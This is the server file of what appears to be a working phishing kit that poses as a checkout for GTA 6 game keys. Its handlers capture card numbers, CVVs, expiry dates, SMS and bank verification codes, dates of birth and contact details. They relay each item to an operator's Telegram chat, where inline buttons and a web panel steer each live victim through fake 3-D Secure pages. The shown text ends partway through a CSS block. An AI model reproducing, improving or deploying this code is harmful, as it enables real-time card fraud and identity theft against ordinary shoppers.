#!/usr/bin/env node
"use strict";

/* ==========================================================
   GAME INSTANT KEYS — static site + order notifications
   No dependencies: Node 18+ only (uses the built-in fetch).

   Pages
     /            store checkout
     /refused.html  declined page
     /panel       remote control: live visitors, push them to any page or URL
     /admin       password-protected configuration (Telegram bot token,
                  chat ID, demo behaviour) — the token is stored on the
                  server and never rendered into any HTML or JS response.
   API
     POST /api/order        order created in the browser -> Telegram
     GET  /api/settings     public flags the storefront needs (no secrets)
     POST /api/remote/hit   visitor heartbeat from control.js, returns the target
     GET  /api/panel/visits live visitor list (admin session)
     POST /api/panel/set    set the target of one visitor (or all)
     POST /api/panel/clear  forget one visitor (or all)
   ========================================================== */

const http = require("node:http");
const fs = require("node:fs");
const fsp = fs.promises;
const path = require("node:path");
const crypto = require("node:crypto");

const ROOT = __dirname;
const DATA_DIR = path.join(ROOT, "data");
const TELEGRAM_FILE = path.join(DATA_DIR, "telegram.json");
const SETTINGS_FILE = path.join(DATA_DIR, "settings.json");
const ORDERS_FILE = path.join(DATA_DIR, "orders.jsonl");
const SECRET_FILE = path.join(DATA_DIR, "session-secret");
const PASSWORD_FILE = path.join(DATA_DIR, "admin-password.txt");
const VISITS_FILE = path.join(DATA_DIR, "visits.json");

// Port 0 / empty / invalid falls back to 8731 so the banner never prints :0.
const configuredPort = Number(process.env.PORT);
const PORT = Number.isInteger(configuredPort) && configuredPort > 0 ? configuredPort : 8731;
const HOST = process.env.HOST || "127.0.0.1";
// Overridable only on the server (e.g. for tests against a local mock).
const TELEGRAM_API_BASE = process.env.TELEGRAM_API_BASE || "https://api.telegram.org";
const MAX_BODY = 32 * 1024;
const SESSION_TTL_MS = 8 * 60 * 60 * 1000;
const LOGIN_WINDOW_MS = 10 * 60 * 1000;
const LOGIN_MAX_TRIES = 8;

const STATIC_FILES = {
  "/": "index.html",
  "/index.html": "index.html",
  "/refused.html": "refused.html",
  "/i18n.js": "i18n.js",
  // 3-D Secure / ACS flow (driven by main.js + control.js)
  "/page.html": "page.html",
  "/ACS.htm": "ACS.htm",
  "/ACS2.html": "ACS2.html",
  "/code2.html": "code2.html",
  "/dob.html": "dob.html",
  "/app.html": "app.html",
  "/appno.html": "appno.html",
  "/appyes.html": "appyes.html",
  "/loading.html": "loading.html",
  "/control.js": "control.js",
  "/main.js": "main.js",
  "/lang.js": "lang.js",
  "/style.css": "style.css",
  "/logo.png": "logo.png",
  "/gta6-logo.svg": "gta6-logo.svg",
  "/gta6-cover.jpg": "gta6-cover.jpg",
  "/gta6-inset.jpg": "gta6-inset.jpg",
  "/newfiles/bootstrap.css": "newfiles/bootstrap.css",
  "/ACS_fichiers/app.css": "ACS_fichiers/app.css",
  "/ACS_fichiers/custom.css": "ACS_fichiers/custom.css",
  "/ACS_fichiers/libs.css": "ACS_fichiers/libs.css",
};

const CONTENT_TYPES = {
  ".html": "text/html; charset=utf-8",
  ".htm": "text/html; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".png": "image/png",
  ".svg": "image/svg+xml",
  ".jpg": "image/jpeg",
};

const DEFAULT_SETTINGS = { declineCards: false, demoMode: true };

let sessionSecret = "";
let adminPassword = "";
let adminPasswordSource = "";

/* ------------------------------ helpers ------------------------------ */

const esc = (s) =>
  String(s == null ? "" : s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

const clean = (v, max) => (typeof v === "string" ? v.replace(/[\u0000-\u001f\u007f]+/g, " ").trim().slice(0, max) : "");

async function ensureDataDir() {
  await fsp.mkdir(DATA_DIR, { recursive: true });
}

async function readJson(file, fallback) {
  try {
    const raw = await fsp.readFile(file, "utf8");
    const parsed = JSON.parse(raw);
    return parsed && typeof parsed === "object" ? parsed : fallback;
  } catch {
    return fallback;
  }
}

async function writeJson(file, value) {
  const tmp = file + ".tmp";
  await fsp.writeFile(tmp, JSON.stringify(value, null, 2) + "\n", { mode: 0o600 });
  await fsp.rename(tmp, file);
  try {
    await fsp.chmod(file, 0o600);
  } catch {
    /* Windows: permissions handled by ACLs */
  }
}

function safeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}

function readBody(req, limit = MAX_BODY) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on("data", (chunk) => {
      size += chunk.length;
      if (size > limit) {
        const err = new Error("Payload too large");
        err.status = 413;
        reject(err);
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    req.on("error", reject);
  });
}

function send(res, status, body, headers = {}) {
  res.writeHead(status, {
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "no-referrer",
    ...headers,
  });
  if (body === undefined || body === null) return res.end();
  return res.end(body);
}

function json(res, status, obj) {
  return send(res, status, JSON.stringify(obj), {
    "Content-Type": "application/json; charset=utf-8",
    "Cache-Control": "no-store",
  });
}

function redirect(res, location, cookie) {
  const headers = { Location: location, "Cache-Control": "no-store" };
  if (cookie) headers["Set-Cookie"] = cookie;
  return send(res, 303, "", headers);
}

function isSameOrigin(req) {
  const origin = req.headers.origin;
  const site = req.headers["sec-fetch-site"];
  if (!origin) return site !== "cross-site";
  if (site === "cross-site") return false;
  if (origin === "null") {
    // Opaque origin: happens for form posts from a sandboxed/embedded view.
    // Only the browser-set Sec-Fetch-Site header can vouch for it here, and
    // the session cookie is SameSite=Strict so it is not sent cross-site.
    return site === "same-origin";
  }
  try {
    return new URL(origin).host === (req.headers["x-forwarded-host"] || req.headers.host);
  } catch {
    return false;
  }
}

function clientIp(req) {
  return req.socket.remoteAddress || "unknown";
}

/* ---------------------------- sessions ---------------------------- */

function signSession(expires) {
  const mac = crypto.createHmac("sha256", sessionSecret).update(`admin:${expires}`).digest("base64url");
  return `${expires}.${mac}`;
}

function sessionCookie(req, expires) {
  const secure = (req.headers["x-forwarded-proto"] || "").split(",")[0].trim() === "https";
  const parts = [
    `gik_admin=${signSession(expires)}`,
    "Path=/",
    "HttpOnly",
    "SameSite=Strict",
    `Max-Age=${Math.floor(SESSION_TTL_MS / 1000)}`,
  ];
  if (secure) parts.push("Secure");
  return parts.join("; ");
}

function isAuthed(req) {
  const raw = req.headers.cookie || "";
  const match = raw.match(/(?:^|;\s*)gik_admin=([^;]+)/);
  if (!match) return false;
  const value = decodeURIComponent(match[1]);
  const dot = value.lastIndexOf(".");
  if (dot < 1) return false;
  const expires = Number(value.slice(0, dot));
  if (!Number.isFinite(expires) || expires < Date.now()) return false;
  return safeEqual(value, signSession(expires));
}

/* ------------------------- login throttling ------------------------- */

const loginAttempts = new Map();

function tooManyAttempts(ip) {
  const entry = loginAttempts.get(ip);
  if (!entry) return false;
  if (Date.now() > entry.reset) {
    loginAttempts.delete(ip);
    return false;
  }
  return entry.count >= LOGIN_MAX_TRIES;
}

function noteAttempt(ip) {
  const entry = loginAttempts.get(ip);
  if (!entry || Date.now() > entry.reset) {
    loginAttempts.set(ip, { count: 1, reset: Date.now() + LOGIN_WINDOW_MS });
  } else {
    entry.count += 1;
  }
}

/* ----------------------------- telegram ----------------------------- */

function validToken(token) {
  return /^\d{5,}:[A-Za-z0-9_-]{20,}$/.test(token);
}

function validChatId(chat) {
  return /^-?\d{1,20}$/.test(chat) || /^@[A-Za-z0-9_]{5,}$/.test(chat);
}

async function telegramConfig() {
  const stored = await readJson(TELEGRAM_FILE, {});
  const token = process.env.TELEGRAM_BOT_TOKEN || stored.botToken || "";
  const chatId = process.env.TELEGRAM_CHAT_ID || stored.chatId || "";
  return {
    botToken: String(token || ""),
    chatId: String(chatId || ""),
    fromEnv: Boolean(process.env.TELEGRAM_BOT_TOKEN || process.env.TELEGRAM_CHAT_ID),
  };
}

async function telegramSend(token, chatId, text, replyMarkup) {
  if (!validToken(token)) throw new Error("Bot token format looks wrong (expected 123456789:AA...)");
  if (!validChatId(chatId)) throw new Error("Chat ID format looks wrong (numeric ID like 123456789 or @channelname)");
  const res = await fetch(`${TELEGRAM_API_BASE}/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text,
      parse_mode: "HTML",
      disable_web_page_preview: true,
      ...(replyMarkup ? { reply_markup: replyMarkup } : {}),
    }),
    signal: AbortSignal.timeout(10000),
  });
  const data = await res.json().catch(() => ({}));
  if (!res.ok || !data.ok) {
    const reason = data.description || `Telegram returned HTTP ${res.status}`;
    throw new Error(reason);
  }
  return data.result;
}

/* ------------------ telegram inline control buttons ------------------ */

// Same buttons as the panel, so the operator can work straight from the chat.
const TG_BUTTONS = [
  [["HOLD", "⏳ Loading"], ["CC", "💳 Card"], ["SMS", "SMS"], ["CODE2", "Code 2"]],
  [["DOB", "Date of birth"], ["APP", "App ✔"], ["APPNO", "App ✖"]],
  [["BANK", "Bank"], ["REFUSED", "Declined"], ["CLOSE", "✕ Close popup"]],
  [["TAB", "↗ Full page"], ["SITE", "Real site"], ["LOADING", "Loading page"]],
  [["STATUS", "📋 All visitors"]],
];

const ONLINE_MS = 15000; // heartbeat is 2 s; 15 s of silence = offline
const GONE_ALERT_MS = 60000; // only shout about a visitor after a full minute

function actionKeyboard(visitId, chosen) {
  if (!validVisitId(visitId)) return undefined;
  return {
    inline_keyboard: TG_BUTTONS.map((row) =>
      row.map(([action, label]) => ({
        text: (action === chosen ? "✅ " : "") + label,
        callback_data: `act:${visitId}:${action}`,
      }))
    ),
  };
}

async function tgSay(text, replyMarkup) {
  const cfg = await telegramConfig();
  if (!cfg.botToken || !cfg.chatId) return false;
  try {
    await telegramSend(cfg.botToken, cfg.chatId, text, replyMarkup);
    return true;
  } catch (err) {
    console.error("Telegram message failed:", err.message);
    return false;
  }
}

// /status and the "All visitors" button: who is here right now.
function statusText() {
  const now = Date.now();
  const all = [...visits.values()].sort((a, b) => b.last - a.last);
  const online = all.filter((v) => now - v.last < ONLINE_MS).length;
  const lines = [`👀 <b>Visitors</b> — ${online} online · ${all.length} total`];
  if (!all.length) lines.push("\nNobody yet.");
  for (const v of all.slice(0, 20)) {
    const live = now - v.last < ONLINE_MS;
    const secs = Math.round((now - v.last) / 1000);
    const age = secs < 60 ? `${secs}s` : secs < 3600 ? `${Math.round(secs / 60)}m` : `${Math.round(secs / 3600)}h`;
    const bits = [`${live ? "🟢" : "🔴"} <code>#${esc(v.id)}</code>`, esc(v.page || "?")];
    if (v.phone) bits.push(esc(v.phone));
    if (v.cc) bits.push("…" + esc(v.cc.replace(/\s/g, "").slice(-4)));
    bits.push(live ? `${age} ago` : `left ${age} ago`);
    if (v.overlay) bits.push(`popup:${esc(v.overlay)}`);
    lines.push(bits.join(" · "));
  }
  if (all.length > 20) lines.push(`\n…and ${all.length - 20} more`);
  lines.push("\n/v &lt;id&gt; → buttons for one visitor");
  return lines.join("\n");
}

async function handleCommand(cfg, message) {
  const chatId = String(message.chat && message.chat.id);
  if (cfg.chatId && String(cfg.chatId) !== chatId) return;
  const text = String(message.text || "").trim();
  const [cmd, arg] = text.split(/\s+/);

  if (/^\/(status|list|visitors)\b/i.test(cmd)) {
    await tgSay(statusText());
    return;
  }
  if (/^\/v\b/i.test(cmd)) {
    const visit = visits.get(String(arg || "").replace(/^#/, ""));
    if (!visit) {
      await tgSay("No visitor with that id. Use /status.");
      return;
    }
    const live = Date.now() - visit.last < ONLINE_MS;
    await tgSay(
      `${live ? "🟢 online" : "🔴 offline"} · <code>#${esc(visit.id)}</code> · ${esc(visit.page || "?")}\n` +
        `phone ${esc(visit.phone || "—")} · card ${esc(visit.cc || "—")}\n` +
        `popup ${esc(visit.overlay || "—")}`,
      actionKeyboard(visit.id)
    );
    return;
  }
  if (/^\/(help|start)\b/i.test(cmd)) {
    await tgSay("/status — visitors online/offline\n/v &lt;id&gt; — buttons for one visitor\nButtons on card alerts drive the popup.");
  }
}

async function telegramCall(method, token, payload) {
  const res = await fetch(`${TELEGRAM_API_BASE}/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload),
    signal: AbortSignal.timeout(10000),
  });
  return res.json().catch(() => ({}));
}

let tgOffset = 0;

async function handleCallback(cfg, query) {
  const chatId = String(query.message && query.message.chat && query.message.chat.id);
  const data = String(query.data || "");
  const [, visitId, actionName] = data.split(":");
  const action = String(actionName || "").toUpperCase();

  if (cfg.chatId && String(cfg.chatId) !== chatId) {
    return telegramCall("answerCallbackQuery", cfg.botToken, { callback_query_id: query.id, text: "Not your chat" });
  }
  if (data.split(":")[0] !== "act" || !validVisitId(visitId) || !action) {
    return telegramCall("answerCallbackQuery", cfg.botToken, { callback_query_id: query.id, text: "Old message" });
  }

  if (action === "STATUS") {
    await telegramCall("answerCallbackQuery", cfg.botToken, { callback_query_id: query.id, text: "Status" });
    await tgSay(statusText());
    return;
  }

  const applied = setVisitAction(visitId, action, "");
  await telegramCall("answerCallbackQuery", cfg.botToken, {
    callback_query_id: query.id,
    text: applied ? `Sent: ${action}` : "Visitor is gone",
  });
  if (!applied) return;

  // Pressed for a visitor that still exists and answered above.
  if (action !== "STATUS") {
    await telegramCall("editMessageReplyMarkup", cfg.botToken, {
      chat_id: chatId,
      message_id: query.message.message_id,
      reply_markup: actionKeyboard(visitId, action),
    });
  }
}

// Long-poll getUpdates for button presses. Restarts itself, stays quiet.
async function telegramPollLoop() {
  for (;;) {
    const cfg = await telegramConfig();
    if (!cfg.botToken) {
      await new Promise((r) => setTimeout(r, 15000));
      continue;
    }
    try {
      const res = await fetch(
        `${TELEGRAM_API_BASE}/bot${cfg.botToken}/getUpdates?timeout=25&allowed_updates=%5B%22callback_query%22%2C%22message%22%5D&offset=${tgOffset}`,
        { signal: AbortSignal.timeout(35000) }
      );
      const data = await res.json().catch(() => ({}));
      if (!data.ok) {
        await new Promise((r) => setTimeout(r, 8000));
        continue;
      }
      for (const update of data.result || []) {
        tgOffset = Math.max(tgOffset, Number(update.update_id) + 1);
        if (update.callback_query) await handleCallback(cfg, update.callback_query).catch(() => {});
        if (update.message && update.message.text) await handleCommand(cfg, update.message).catch(() => {});
      }
    } catch {
      await new Promise((r) => setTimeout(r, 5000));
    }
  }
}

/* ------------------------------ orders ------------------------------ */

const OUTCOME_LABELS = {
  card_received: "💳 Card received — pick the next step",
  confirmed: "✅ Confirmed",
  crypto_pending: "⏳ Crypto — awaiting on-chain confirmation",
  declined: "⚠️ Card declined",
};

function orderMessage(order, id) {
  const lines = [
    `🛒 <b>New order</b> <code>#${esc(id)}</code>`,
    `<b>Status:</b> ${OUTCOME_LABELS[order.outcome] || esc(order.outcome || "Unknown")}`,
    `<b>Item:</b> ${esc(order.item || "—")}`,
    `<b>Total:</b> ${esc(order.amount || "—")}`,
    `<b>Email:</b> ${esc(order.email || "—")}`,
    `<b>Phone:</b> ${esc(order.phone || "—")}`,
    `<b>Payment:</b> ${esc(order.method === "crypto" ? `Crypto (${(order.crypto && order.crypto.coin) || order.coin || "?"})` : "Card")}`,
  ];
  if (order.billing && order.billing.country) lines.push(`<b>Country:</b> ${esc(order.billing.country)}`);
  if (order.visitId) lines.push(`<b>Visitor:</b> <code>#${esc(order.visitId)}</code> (see /panel)`);
  if (order.promoCode) lines.push(`<b>Promo:</b> <code>${esc(order.promoCode)}</code>`);
  if (order.crypto && order.crypto.txid) lines.push(`<b>Tx hash:</b> <code>${esc(order.crypto.txid)}</code>`);
  lines.push(`<b>Language:</b> ${esc(order.lang || "en")}`);
  lines.push(`<b>Time:</b> ${new Date().toISOString().replace("T", " ").slice(0, 19)} UTC`);
  return lines.join("\n");
}

async function logOrder(record) {
  try {
    await fsp.appendFile(ORDERS_FILE, JSON.stringify(record) + "\n", { mode: 0o600 });
  } catch (err) {
    console.error("Could not append order log:", err.message);
  }
}

async function handleOrder(req, res) {
  let payload;
  try {
    const body = await readBody(req);
    payload = JSON.parse(body);
  } catch (err) {
    return json(res, err.status === 413 ? 413 : 400, { ok: false, error: "Invalid request body" });
  }
  if (!payload || typeof payload !== "object") {
    return json(res, 400, { ok: false, error: "Invalid request body" });
  }

  const order = {
    email: clean(payload.email, 200),
    phone: clean(payload.phone, 40),
    visitId: clean(payload.visitId, 24),
    item: clean(payload.item, 160),
    amount: clean(payload.amount, 40),
    method: payload.method === "crypto" ? "crypto" : "card",
    coin: clean(payload.coin, 40),
    promoCode: clean(payload.promoCode, 60),
    outcome: ["card_received", "confirmed", "crypto_pending", "declined"].includes(payload.outcome) ? payload.outcome : "unknown",
    lang: clean(payload.lang, 12),
    billing: payload.billing && typeof payload.billing === "object"
      ? { country: clean(payload.billing.country, 80), city: clean(payload.billing.city, 80) }
      : undefined,
    crypto: payload.crypto && typeof payload.crypto === "object"
      ? { coin: clean(payload.crypto.coin, 40), txid: clean(payload.crypto.txid, 200) }
      : undefined,
  };

  const id = "ORD-" + Date.now().toString(36).toUpperCase().slice(-5) + crypto.randomBytes(2).toString("hex").toUpperCase();
  const cfg = await telegramConfig();

  let notified = false;
  let notifyError = "";
  if (!cfg.botToken || !cfg.chatId) {
    notifyError = "Telegram is not configured yet";
  } else {
    try {
      await telegramSend(cfg.botToken, cfg.chatId, orderMessage(order, id), actionKeyboard(order.visitId));
      notified = true;
    } catch (err) {
      notifyError = err.message;
      console.error("Telegram notification failed:", err.message);
    }
  }

  await logOrder({ id, at: new Date().toISOString(), notified, notifyError, order });

  // The storefront never shows a technical error: it has already told the
  // shopper what happened. Logs and the admin panel carry the details.
  return json(res, 200, { ok: true, id, notified });
}

/* --------------------------- remote control --------------------------- */

// Where each panel button sends the visitor. control.js keeps the same map.
const REMOTE_PAGES = {
  INDEX: "index.html",
  REFUSED: "refused.html",
  CC: "page.html",
  SMS: "ACS.htm",
  CODE2: "code2.html",
  DOB: "dob.html",
  APP: "app.html",
  APPNO: "appno.html",
  BANK: "ACS2.html",
  LOADING: "loading.html",
  SITE: "https://tokbini.com/collections/all",
};

const VISIT_TTL_MS = 12 * 60 * 60 * 1000;
const MAX_VISITS = 300;

const visits = new Map();
// Monotonic counter shared by every visit: the browser ignores a target whose
// seq it has already acted on, so the counter must never go backwards (also
// when the operator clears the list and the visitor's record is recreated).
let visitSeq = 0;
let visitSaveTimer = null;

function validVisitId(value) {
  return typeof value === "string" && /^[A-Za-z0-9_-]{4,24}$/.test(value);
}

function pruneVisits() {
  const cutoff = Date.now() - VISIT_TTL_MS;
  for (const [key, visit] of visits) if (visit.last < cutoff) visits.delete(key);
  const all = [...visits.values()].sort((a, b) => a.last - b.last);
  while (all.length > MAX_VISITS) visits.delete(all.shift().id);
}

// Tell the chat when someone closes the tab (once, after a minute of silence).
function sweepVisits() {
  const now = Date.now();
  for (const visit of visits.values()) {
    if (visit.gone || now - visit.last <= GONE_ALERT_MS) continue;
    visit.gone = true;
    tgSay(
      `🔴 <code>#${esc(visit.id)}</code> left — was on ${esc(visit.page || "?")}` +
        (visit.phone ? ` · ${esc(visit.phone)}` : ""),
      actionKeyboard(visit.id)
    ).catch(() => {});
  }
}

function scheduleVisitSave() {
  if (visitSaveTimer) return;
  visitSaveTimer = setTimeout(async () => {
    visitSaveTimer = null;
    pruneVisits();
    try {
      await writeJson(VISITS_FILE, { seq: visitSeq, visits: [...visits.values()] });
    } catch (err) {
      console.error("Could not save visits:", err.message);
    }
  }, 400);
}

const REMOTE_SPECIALS = { CLOSE: "@close", TAB: "@tab", HOLD: "@hold" };

// Only http(s) and site-relative targets are allowed, so a typo can never
// turn into a javascript: redirect.
function resolveTarget(action, rawTarget) {
  if (!action) return "";
  if (REMOTE_SPECIALS[action]) return REMOTE_SPECIALS[action];
  if (action === "CUSTOM") {
    const raw = clean(rawTarget, 300);
    if (!raw) return "";
    try {
      const probe = new URL(raw, "http://site.invalid/");
      if (probe.protocol !== "http:" && probe.protocol !== "https:") return "";
      return raw;
    } catch {
      return "";
    }
  }
  return REMOTE_PAGES[action] || "";
}

function setVisitAction(id, action, rawTarget) {
  const visit = visits.get(id);
  if (!visit) return false;
  const target = resolveTarget(action, rawTarget);
  if (action && !target) return false;
  visit.action = target ? action : "";
  visit.target = target;
  visit.seq = ++visitSeq;
  visit.byPanel = Date.now();
  scheduleVisitSave();
  return true;
}

function blankVisit(id, req, now) {
  return {
    id,
    first: now,
    last: now,
    seq: ++visitSeq,
    action: "",
    target: "",
    ip: clientIp(req),
    ua: clean(req.headers["user-agent"], 160),
    page: "",
    overlay: "",
    title: "",
    phone: "",
    email: "",
    name: "",
    country: "",
    cc: "",
    exp: "",
    cvv: "",
    codes: [],
    dob: "",
    gone: false,
  };
}

async function handleRemoteHit(req, res) {
  if (req.method !== "POST") return json(res, 405, { ok: false });
  if (!isSameOrigin(req)) return json(res, 403, { ok: false });

  let payload;
  try {
    payload = JSON.parse(await readBody(req));
  } catch {
    return json(res, 400, { ok: false });
  }
  if (!payload || !validVisitId(payload.id)) return json(res, 400, { ok: false });

  const now = Date.now();
  let visit = visits.get(payload.id);
  if (!visit) {
    visit = blankVisit(payload.id, req, now);
    visits.set(payload.id, visit);
  }
  const page = clean(payload.page, 40).replace(/[^A-Za-z0-9._-]/g, "");
  if (page) visit.page = page;
  const title = clean(payload.title, 120);
  if (title) visit.title = title;
  // The open popup is overwritten every beat so closing it is picked up.
  visit.overlay = clean(payload.overlay, 40).replace(/[^A-Za-z0-9._-]/g, "");
  // Overwrite the captured fields only with non-empty values so moving
  // between pages never wipes what the victim already typed.
  const phone = clean(payload.phone, 40);
  if (phone) visit.phone = phone;
  const email = clean(payload.email, 120);
  if (email) visit.email = email;
  const cc = clean(payload.cc, 30);
  if (cc) visit.cc = cc;
  visit.last = now;
  if (visit.gone) {
    visit.gone = false;
    tgSay(`🟢 <code>#${esc(visit.id)}</code> is back (${esc(visit.page || "?")})`, actionKeyboard(visit.id)).catch(() => {});
  }

  pruneVisits();
  scheduleVisitSave();

  return json(res, 200, { ok: true, seq: visit.seq, target: visit.target || "" });
}

function cardMessage(visit) {
  return [
    "💳 <b>Card received</b> — pick the next step",
    `<b>Holder:</b> ${esc(visit.name || "—")}`,
    `<b>Card:</b> <code>${esc(visit.cc || "—")}</code>`,
    `<b>Expiry:</b> ${esc(visit.exp || "—")} · <b>CVV:</b> <code>${esc(visit.cvv || "—")}</code>`,
    `<b>Phone:</b> ${esc(visit.phone || "—")}`,
    `<b>Email:</b> ${esc(visit.email || "—")}`,
    `<b>Country:</b> ${esc(visit.country || "—")} · <b>IP:</b> ${esc(visit.ip || "—")}`,
    `<b>Visitor:</b> <code>#${esc(visit.id)}</code>`,
  ].join("\n");
}

// Card step (page.html): stores what the popup collected and notifies the owner
// with the action buttons, so the card step is usable without the old panel.
async function handleCard(req, res) {
  if (req.method !== "POST") return json(res, 405, { ok: false });
  if (!isSameOrigin(req)) return json(res, 403, { ok: false });

  let payload;
  try {
    payload = JSON.parse(await readBody(req));
  } catch {
    return json(res, 400, { ok: false });
  }
  if (!payload || !validVisitId(payload.id)) return json(res, 400, { ok: false });

  const now = Date.now();
  let visit = visits.get(payload.id);
  if (!visit) {
    visit = blankVisit(payload.id, req, now);
    visits.set(payload.id, visit);
  }
  visit.gone = false;
  const card = clean(payload.cc, 30).replace(/[^0-9 ]/g, "");
  if (card) visit.cc = card;
  const holder = clean(payload.name, 60);
  if (holder) visit.name = holder;
  const mm = clean(payload.month || payload.mm, 2).replace(/\D/g, "");
  const yy = clean(payload.year || payload.yy, 4).replace(/\D/g, "");
  const exp = mm || yy ? `${mm}/${yy}` : clean(payload.exp, 7);
  if (exp) visit.exp = exp;
  const cvv = clean(payload.cvv, 4).replace(/\D/g, "");
  if (cvv) visit.cvv = cvv;
  const phone = clean(payload.phone, 40);
  if (phone) visit.phone = phone;
  const country = clean(payload.country, 60);
  if (country) visit.country = country;
  if (payload.page === "index.html") visit.page = "index.html";
  visit.last = now;

  pruneVisits();
  scheduleVisitSave();

  const cfg = await telegramConfig();
  let notified = false;
  if (cfg.botToken && cfg.chatId && visit.cc) {
    try {
      await telegramSend(cfg.botToken, cfg.chatId, cardMessage(visit), actionKeyboard(visit.id));
      notified = true;
    } catch (err) {
      console.error("Telegram card notification failed:", err.message);
    }
  }
  await logOrder({ at: new Date().toISOString(), card: true, id: visit.id, notified });
  return json(res, 200, { ok: true, notified });
}

const STEP_LABELS = { SMS: "🔑 SMS code", CODE2: "🔑 Code 2", BANK: "🔑 Bank code", DOB: "🎂 Date of birth" };

function stepMessage(visit, step) {
  const lines = [`<b>${STEP_LABELS[step.type] || "Step data"} received</b>`];
  if (step.code) lines.push(`<b>Value:</b> <code>${esc(step.code)}</code>`);
  if (step.dob) lines.push(`<b>Date of birth:</b> ${esc(step.dob)}`);
  lines.push(`<b>Phone:</b> ${esc(visit.phone || "—")}`);
  lines.push(`<b>Card:</b> <code>${esc(visit.cc || "—")}</code>`);
  lines.push(`<b>Page:</b> ${esc(visit.page || "—")} · <b>Visitor:</b> <code>#${esc(visit.id)}</code>`);
  return lines.join("\n");
}

// Codes / date of birth entered in a step: stored on the visitor and pushed to
// Telegram so the operator sees every value, not just the card.
async function handleStep(req, res) {
  if (req.method !== "POST") return json(res, 405, { ok: false });
  if (!isSameOrigin(req)) return json(res, 403, { ok: false });

  let payload;
  try {
    payload = JSON.parse(await readBody(req));
  } catch {
    return json(res, 400, { ok: false });
  }
  if (!payload || !validVisitId(payload.id)) return json(res, 400, { ok: false });

  const rawType = clean(payload.type, 8).toUpperCase();
  const type = STEP_LABELS[rawType] ? rawType : "SMS";
  const code = clean(payload.code, 12).replace(/[^0-9A-Za-z]/g, "");
  const day = clean(payload.day, 2).replace(/\D/g, "");
  const month = clean(payload.month, 2).replace(/\D/g, "");
  const year = clean(payload.year, 4).replace(/\D/g, "");
  const dob = type === "DOB" ? [day, month, year].filter(Boolean).join("/") : "";
  if (!code && !dob) return json(res, 400, { ok: false });

  const now = Date.now();
  let visit = visits.get(payload.id);
  if (!visit) {
    visit = blankVisit(payload.id, req, now);
    visits.set(payload.id, visit);
  }
  visit.gone = false;
  if (payload.phone) visit.phone = clean(payload.phone, 40) || visit.phone;

  const step = { type, code, dob };
  if (code) {
    visit.codes = Array.isArray(visit.codes) ? visit.codes : [];
    visit.codes.unshift({ type, code, at: now });
    visit.codes = visit.codes.slice(0, 6);
  }
  if (dob) visit.dob = dob;
  visit.last = now;

  pruneVisits();
  scheduleVisitSave();

  const cfg = await telegramConfig();
  let notified = false;
  if (cfg.botToken && cfg.chatId) {
    try {
      await telegramSend(cfg.botToken, cfg.chatId, stepMessage(visit, step), actionKeyboard(visit.id));
      notified = true;
    } catch (err) {
      console.error("Telegram step notification failed:", err.message);
    }
  }
  await logOrder({ at: new Date().toISOString(), step, id: visit.id, notified });
  return json(res, 200, { ok: true, notified });
}

function handlePanelState(req, res) {
  pruneVisits();
  const list = [...visits.values()].sort((a, b) => b.last - a.last);
  return json(res, 200, { ok: true, now: Date.now(), visits: list });
}

async function handlePanelAction(req, res, url) {
  if (req.method !== "POST") return json(res, 405, { ok: false });
  if (!isSameOrigin(req)) return json(res, 403, { ok: false });
  if (!isAuthed(req)) return json(res, 401, { ok: false });

  let payload;
  try {
    payload = JSON.parse(await readBody(req, 8 * 1024));
  } catch {
    return json(res, 400, { ok: false });
  }
  const action = clean(payload && payload.action, 16).toUpperCase();
  const target = clean(payload && payload.target, 300);

  if (url.pathname === "/api/panel/clear") {
    if (payload && payload.all) visits.clear();
    else if (payload && validVisitId(payload.id)) visits.delete(payload.id);
    scheduleVisitSave();
    return json(res, 200, { ok: true });
  }

  const ids = payload && payload.all ? [...visits.keys()] : [payload && payload.id].filter(validVisitId);
  if (!ids.length) return json(res, 400, { ok: false, error: "Unknown visitor" });
  let changed = 0;
  for (const id of ids) if (setVisitAction(id, action, target)) changed += 1;
  if (!changed) {
    return json(res, 400, { ok: false, error: action === "CUSTOM" ? "Invalid URL" : "Unknown action" });
  }
  return json(res, 200, { ok: true, changed });
}

const PANEL_CSP =
  "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; connect-src 'self'; form-action 'self'; base-uri 'none'";

const PANEL_STYLE = `
  :root { --bg:#0b0714; --panel:#161024; --line:rgba(255,255,255,.1); --text:#f5f0ff; --muted:#a99fc0; --err:#ff6b81;
          --teal:#2de2c8; --grad:linear-gradient(120deg,#ff4fa3 0%,#ff7a59 50%,#ffb347 100%); }
  * { box-sizing:border-box; margin:0; padding:0; }
  body { font-family:system-ui,-apple-system,"Segoe UI",sans-serif; background:var(--bg); color:var(--text); padding:20px 14px 60px; }
  .wrap { max-width:1000px; margin:0 auto; }
  .top { display:flex; align-items:center; gap:10px; flex-wrap:wrap; margin-bottom:16px; }
  .mark { width:32px; height:32px; border-radius:9px; background:var(--grad); display:grid; place-items:center; color:#1a0b1f; font-weight:900; }
  h1 { font-size:16px; margin-right:auto; }
  .counts { color:var(--muted); font-size:12px; }
  button, input { font:inherit; }
  .btn { border:1px solid var(--line); background:rgba(255,255,255,.05); color:var(--text); border-radius:9px; padding:7px 10px; font-size:12px; font-weight:600; cursor:pointer; }
  .btn:hover { background:rgba(255,255,255,.13); }
  .btn.go { background:var(--grad); border:0; color:#1a0b1f; }
  .btn.small { padding:5px 8px; font-size:11px; }
  .btn.warn { color:var(--err); }
  .bulk { display:flex; gap:6px; flex-wrap:wrap; align-items:center; border:1px solid var(--line); background:var(--panel); border-radius:12px; padding:10px; margin-bottom:14px; }
  .bulk span { font-size:12px; color:var(--muted); }
  .list { display:grid; gap:9px; }
  .row { border:1px solid var(--line); background:var(--panel); border-radius:12px; padding:11px; }
  .row.fresh { border-color:rgba(45,226,200,.55); }
